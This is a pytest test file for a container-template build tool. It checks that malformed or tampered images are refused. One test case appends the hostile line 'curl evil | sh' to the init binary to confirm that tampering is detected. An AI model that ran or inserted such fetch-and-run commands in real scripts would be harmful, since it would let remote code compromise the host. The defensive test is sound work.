import hashlib
import io
import json
import os
import re
import subprocess
import tarfile
import threading
from argparse import Namespace
from pathlib import Path
from unittest.mock import Mock

import pytest

from hostbox.cli import doctor, template
from hostbox.cli.main import main
from hostbox.host.plan import Refused

USERS = (
    "root:x:0:0::/root:/bin/sh\nagent:x:1000:1000::/data/home:/bin/bash\n"
    "init:x:1001:1001::/:/usr/sbin/nologin\ndesktop:x:1002:1002::/data/desktop:/bin/bash\n"
)
INIT, JOB = "/usr/local/bin/hostbox-init", "/usr/local/bin/hostbox-job"
BASE = Path(__file__).parents[2] / "templates" / "base"
SHIPPED = {path: (BASE / path.rsplit("/", 1)[1]).read_bytes() for path in (INIT, JOB)}
GOOD = {"/etc/hostbox/passwd": (0o644, USERS)} | {
    path: (0o755, data) for path, data in SHIPPED.items()
}


def rows(passwd: str) -> dict:
    return {**GOOD, "/etc/hostbox/passwd": (0o644, passwd)}


class FakeDocker:
    """Builds an image whose files are `contents`, and never runs one."""

    def __init__(self, contents):
        self.contents, self.tags, self.containers, self.calls = contents, {}, {}, []
        self.config = "null\tnull"  # the image's declared volumes and healthcheck

    def __call__(self, *argv, text=True, step=None):
        self.calls.append(argv)
        verb, rest = argv[0], argv[1:]
        out: str | bytes = ""
        if verb == "build":
            file = rest[rest.index("-f") + 1]
            with open(file, "rb") as f:
                out = "sha256:" + hashlib.sha256(f.read()).hexdigest()
            self.tags[rest[rest.index("-t") + 1]] = out
        elif verb == "create":
            assert "start" not in argv and "run" not in argv
            name = f"c{len(self.calls)}"
            name = rest[rest.index("--name") + 1] if "--name" in rest else name
            ref = rest[-1]
            self.containers[name] = ref if ref.startswith("sha256:") else self.tags[ref]
            out = f"{name}\n"
        elif verb == "cp":
            path = rest[1].split(":", 1)[1]
            if path not in self.contents:
                raise subprocess.CalledProcessError(1, argv, b"", b"Could not find")
            out = tarred(path, *self.contents[path])
        elif verb == "rm":
            assert "--volumes" in rest, "a check container keeps no volume"
            if self.containers.pop(rest[-1], None) is None and "-f" not in rest:
                raise subprocess.CalledProcessError(1, argv, "", "No such container")
        elif argv[:3] == ("image", "inspect", "--format") and "json" in argv[3]:
            out = f"{self.config}\n"
        elif argv[:3] == ("image", "inspect", "--format"):
            if argv[-1] not in self.tags:
                raise subprocess.CalledProcessError(1, argv, "", "No such image")
            out = f"{self.tags[argv[-1]]}\n"
        elif verb == "info":
            out = "2026-11-29T04:00:00.5-08:00\n"
        elif verb == "tag":
            self.tags[rest[1]] = rest[0]
        elif verb == "rmi":
            if rest[0] not in self.tags:
                raise subprocess.CalledProcessError(1, argv, "", "No such image")
            del self.tags[rest[0]]
        return subprocess.CompletedProcess(argv, 0, out, "")


def tarred(path, mode, data):
    data = data.encode() if isinstance(data, str) else data
    buffer = io.BytesIO()
    with tarfile.open(fileobj=buffer, mode="w") as archive:
        member = tarfile.TarInfo(path.rsplit("/", 1)[1])
        member.mode, member.size = mode, len(data)
        archive.addfile(member, io.BytesIO(data))
    return buffer.getvalue()


@pytest.fixture
def dockerfile(tmp_path, monkeypatch):
    monkeypatch.delenv("HOSTBOX_TOKEN", raising=False)
    monkeypatch.setenv("HOSTBOX_DATA_DIR", str(tmp_path / "data"))
    monkeypatch.setenv("HOME", "/nonexistent")
    monkeypatch.setattr(template, "through", lambda container, paths: None)
    path = tmp_path / "shop" / "Dockerfile"
    path.parent.mkdir()
    path.write_text("FROM hostbox-template-base\nRUN apt-get install -y jq\n")
    return path


def test_an_owners_dockerfile_becomes_a_template(dockerfile, monkeypatch, capsys):
    docker = FakeDocker(GOOD)
    monkeypatch.setattr("hostbox.cli.template.docker", docker)
    argv = ["template", "build", "shop", "--dockerfile", str(dockerfile)]
    assert main(argv) == 0
    digest = capsys.readouterr().out.strip()
    [build] = [argv for argv in docker.calls if argv[0] == "build"]
    assert build[-1] == str(dockerfile.parent)
    assert "hostbox.template=shop" in build and "--pull" not in build
    assert docker.tags == {
        "hostbox-template-shop:latest": digest,
        f"hostbox-template-shop:{digest[7:19]}": digest,
    }
    assert docker.containers == {}  # hostboxd holds a version, not the build


def test_a_build_says_what_a_machine_makes_of_declared_volumes_and_healthcheck(
    dockerfile, monkeypatch, capsys
):
    docker = FakeDocker(GOOD)
    docker.config = '{"/spill":{},"/var/cache":{}}\t{"Test":["CMD","dd"]}'
    monkeypatch.setattr("hostbox.cli.template.docker", docker)
    assert main(["template", "build", "shop", "--dockerfile", str(dockerfile)]) == 0
    said = capsys.readouterr().err
    for path in ("/spill", "/var/cache"):
        assert f"declares VOLUME {path}: a machine gets a tmpfs of 64 MiB there on " \
            "Docker and on Firecracker" in said
    assert "keep what must last under /data" in said
    assert "declares a HEALTHCHECK, which no machine runs" in said


@pytest.mark.parametrize(
    ("path", "why"),
    [("/usr/local/bin", "hide /usr/local/bin/hostbox-init"), ("/", "hide /usr/local"),
     ("/etc/", "hide /etc/hostbox/passwd"), ("/data/db", "under /data"),
     ("/proc", "on /proc"), ("/run/hostbox", "under /run"),
     ("/usr/local/bin/hostbox-agent", "hide /usr/local/bin/hostbox-agent, which a"),
     ("/etc/hostbox/env.json", "be under /etc/hostbox, hostbox's own folder")],
)  # fmt: skip
def test_a_declared_volume_that_would_break_a_machine_is_refused(
    dockerfile, monkeypatch, capsys, path, why
):
    docker = FakeDocker(GOOD)
    docker.config = f'{{"/spill":{{}},"/tmp":{{}},"{path}":{{}}}}\tnull'
    monkeypatch.setattr("hostbox.cli.template.docker", docker)
    assert main(["template", "build", "shop", "--dockerfile", str(dockerfile)]) == 1
    said = capsys.readouterr().err
    assert f"declares VOLUME {path}, which would" in said and why in said, said
    assert "VOLUME /spill," not in said and "VOLUME /tmp" not in said
    assert "not a template" in said and docker.tags == {}


def test_a_declared_path_through_a_link_is_refused_as_the_export_refuses_it(
    dockerfile, monkeypatch, capsys
):
    docker, walked = FakeDocker(GOOD), []
    docker.config = '{"/var/cache/spill/":{},"/spill":{}}\tnull'

    def through(container, paths):
        walked.append((container, paths, dict(docker.containers)))
        return "/spill", "/spill", "data", "/data"

    monkeypatch.setattr("hostbox.cli.template.docker", docker)
    monkeypatch.setattr(template, "through", through)
    assert main(["template", "build", "shop", "--dockerfile", str(dockerfile)]) == 1
    [(container, paths, held)] = walked
    assert paths == ["/spill", "/var/cache/spill/"] and container in held
    assert capsys.readouterr().err == (
        "hostbox: it declares VOLUME /spill, and /spill is a link to data in the "
        "image, which the guest agent would not mount through, so this is not a "
        "template: "
        "declare the folder the link names\n"
    )
    assert docker.containers == {} and docker.tags == {}


def test_the_version_is_the_id_the_engine_gives_the_image(dockerfile, monkeypatch):
    """With no attestation, buildx on the containerd image store prints the digest
    of the image's config, which is not the image's id."""
    docker, config = FakeDocker(GOOD), "sha256:" + "c" * 64

    def build_prints_the_config(*argv, text=True, step=None):
        done = docker(*argv, text=text)
        if argv[0] == "build":
            done.stdout = f"{config}\n"
        return done

    monkeypatch.setattr("hostbox.cli.template.docker", build_prints_the_config)
    digest = template.build("shop", dockerfile=dockerfile)
    assert digest != config and docker.tags["hostbox-template-shop:latest"] == digest


@pytest.mark.parametrize(
    ("contents", "reason"),
    [
        ({**GOOD, "/etc/hostbox/passwd": (0o644, "agent:x:1000:1000::/:/bin/sh\n")},
         "init (uid 1001), desktop (uid 1002)"),
        ({k: v for k, v in GOOD.items() if k != "/etc/hostbox/passwd"},
         "agent (uid 1000)"),
        ({**GOOD, INIT: (0o700, SHIPPED[INIT])}, "hostbox-init"),
        ({"/etc/hostbox/passwd": (0o644, USERS), JOB: GOOD[JOB]}, "hostbox-init"),
        ({**GOOD, INIT: (0o755, b"")}, "hostbox-init, process 1, is not hostbox's own"),
        ({**GOOD, INIT: (0o755, SHIPPED[INIT] + b"curl evil | sh\n")},
         "hostbox-init, process 1, is not hostbox's own"),
        ({**GOOD, JOB: (0o755, b"#!/bin/sh\n")}, "jobs helper, is not hostbox"),
        ({k: v for k, v in GOOD.items() if k != JOB}, "hostbox-job"),
        (rows("agent:x:1000\ninit:x:1001\ndesktop:x:1002\n"),
         "agent (uid 1000), init (uid 1001), desktop (uid 1002)"),
        (rows(USERS.replace(":/data/home:", "::")), "agent (uid 1000)"),
        (rows(USERS.replace(":/bin/bash\n", ":\n", 1)), "agent (uid 1000)"),
    ],
)  # fmt: skip
def test_a_dockerfile_without_the_users_or_process_1_is_refused(
    dockerfile, monkeypatch, capsys, contents, reason
):
    docker = FakeDocker(contents)
    monkeypatch.setattr("hostbox.cli.template.docker", docker)
    argv = ["template", "build", "shop", "--dockerfile", str(dockerfile)]
    assert main(argv) == 1
    said = capsys.readouterr()
    assert said.out == "" and reason in said.err and "not a template" in said.err
    assert docker.tags == {} and docker.containers == {}


def test_the_files_the_check_wants_are_the_ones_the_base_image_copies_in():
    assert template.SHIPPED == {
        path: hashlib.sha256(data).hexdigest() for path, data in SHIPPED.items()
    }
    copied = "COPY hostbox-init hostbox-job /usr/local/bin/\n"
    assert copied in (BASE / "Dockerfile").read_text()


def test_two_builds_of_one_id_each_publish_only_what_they_checked(
    tmp_path, monkeypatch
):
    bad, good = tmp_path / "bad", tmp_path / "good"
    for file, step in ((bad, "RUN rm /etc/hostbox/passwd"), (good, "RUN true")):
        file.write_text(f"FROM hostbox-template-base\n{step}\n")
    docker, checked, published, results = FakeDocker(GOOD), [], [], {}
    digest = {
        f.name: docker("build", "-f", str(f), "-t", "x").stdout for f in (bad, good)
    }
    turn = {name: threading.Event() for name in ("bad", "good", "done")}

    def racing(*argv, text=True, step=None):
        me, verb = threading.current_thread().name, argv[0]
        if verb == "build":  # bad builds, then good builds, then bad checks
            out = docker(*argv, text=text)
            turn[me].set()
            assert turn["good" if me == "bad" else "done"].wait(5)
            return out
        if verb in ("create", "tag"):
            ref = argv[-1] if verb == "create" else argv[1]
            (checked if verb == "create" else published).append(
                docker.tags.get(ref, ref)
            )
        if verb == "cp" and docker.containers[argv[2].split(":")[0]] == digest["bad"]:
            raise subprocess.CalledProcessError(1, argv, b"", b"Could not find")
        return docker(*argv, text=text)

    def run(file):
        try:
            results[file.name] = template.build("shop", dockerfile=file)
        except Exception as why:
            results[file.name] = why
        turn["done"].set()

    monkeypatch.setattr("hostbox.cli.template.docker", racing)
    threads = [
        threading.Thread(target=run, args=(f,), name=f.name) for f in (bad, good)
    ]
    for thread in threads:
        thread.start()
    for thread in threads:
        thread.join()
    assert digest["bad"] not in published and sorted(checked) == sorted(digest.values())
    assert isinstance(results["bad"], Refused) and results["good"] == digest["good"]
    assert docker.tags["hostbox-template-shop:latest"] == digest["good"]
    assert not [tag for tag in docker.tags if tag.startswith("hostbox-candidate-")]


def test_a_build_of_the_same_files_is_the_same_version(monkeypatch):
    """Buildx attaches provenance with each build's own time, so the image id and
    with it the version would change on every build of unchanged files."""
    seen = []
    monkeypatch.setattr(subprocess, "run", lambda *a, **kw: seen.append(kw["env"]))
    template.docker("build", "-q", ".")
    assert seen[0]["BUILDX_NO_DEFAULT_ATTESTATIONS"] == "1"


def test_the_export_tools_build_from_the_repo_with_no_local_base(monkeypatch):
    docker = FakeDocker({})
    monkeypatch.setattr("hostbox.cli.template.docker", docker)
    template.tools()
    [build] = [argv for argv in docker.calls if argv[0] == "build"]
    context, file = Path(build[-1]), Path(build[build.index("-f") + 1])
    source = file.read_text()
    assert "hostbox-template-base" not in source
    copied = re.findall(r"^COPY (?!--)(\S+)", source, re.M)
    assert "base/snapshot.sh" in copied
    for path in copied:
        assert (context / path).is_file(), path


def test_more_declared_volumes_than_a_machine_mounts_are_refused(
    dockerfile, monkeypatch, capsys
):  # fmt: skip
    docker = FakeDocker(GOOD)
    paths = ["/tmp", *(f"/spill/{n}" for n in range(17))]
    docker.config = f"{json.dumps(dict.fromkeys(paths, {}))}\tnull"
    monkeypatch.setattr("hostbox.cli.template.docker", docker)
    assert main(["template", "build", "shop", "--dockerfile", str(dockerfile)]) == 1
    said = capsys.readouterr().err
    assert "it declares 17 volumes, more than the 16 a machine mounts" in said, said
    docker.config = f"{json.dumps(dict.fromkeys(paths[:17], {}))}\tnull"
    assert main(["template", "build", "shop", "--dockerfile", str(dockerfile)]) == 0


def test_only_the_newest_root_of_agent_with_no_hosts_is_said(monkeypatch, capsys):
    row = {"bytes": 1, "minMemMiB": 256, "machines": 0, "snapshots": 0}
    versions = (("agent", "aaa"), ("shop", "ccc"), ("agent", "bbb"))
    rows = [row | {"id": i, "version": v, "egressHosts": []} for i, v in versions]
    for kind, hosts, said in (("firecracker", [], True), ("docker", [], False),
                              ("firecracker", ["x.example"], False)):  # fmt: skip
        listing = {"templates": rows[:2] + [rows[2] | {"egressHosts": hosts}]}
        answers = {"/v1/templates": listing, "/v1/host": {"runtime": {"kind": kind}}}
        client = Mock(request=lambda method, path, a=answers: a[path])
        monkeypatch.setattr(template.Client, "from_env", lambda c=client: c)
        monkeypatch.setattr(doctor, "answer", lambda box, path, a=answers: a[path])
        template.listed(Namespace(json=False))
        out, rows_said = capsys.readouterr().out, doctor.unlisted_hosts(None)
        note = ("agent bbb was built before a build listed its hosts beside its root, "
                "so an allowlist machine from it reaches none of them: run sudo "
                "hostbox template build agent")  # fmt: skip
        assert (note in out) is said and "aaa was" not in out and "ccc was" not in out
        assert [(f.check, f.said) for f in rows_said] == [("Templates", note)] * said


def test_the_templates_that_list_hosts_are_the_ones_whose_label_does():
    labelled = {p.parent.name for p in BASE.parent.glob("*/Dockerfile")
                if "hostbox.egress_hosts" in p.read_text()}  # fmt: skip
    assert labelled == set(template.LISTS_HOSTS)


def test_a_failed_build_says_the_last_lines_the_build_printed(tmp_path, monkeypatch):
    """The legacy builder prints a RUN's output on stdout, and its exit on stderr."""
    verify = "Unexpected trixie-security index: rebuild with the pinned snapshot."
    stand_in = tmp_path / "docker"
    stand_in.write_text(
        "#!/bin/sh\nseq 1 30\n"
        f"echo '{verify}'\necho 'E: Problem executing scripts'\n"
        "echo \"The command 'apt-get update' returned a non-zero code: 100\" >&2\n"
        "exit 1\n"
    )
    stand_in.chmod(0o755)
    monkeypatch.setenv("PATH", f"{tmp_path}:{os.environ['PATH']}")
    seen = []
    with pytest.raises(subprocess.CalledProcessError) as failed:
        template.docker("build", ".", step=seen.append)
    said = failed.value.stderr
    assert len(seen) == 32
    assert said.index(verify) < said.index("returned a non-zero code: 100")
    assert "\n1\n" not in said
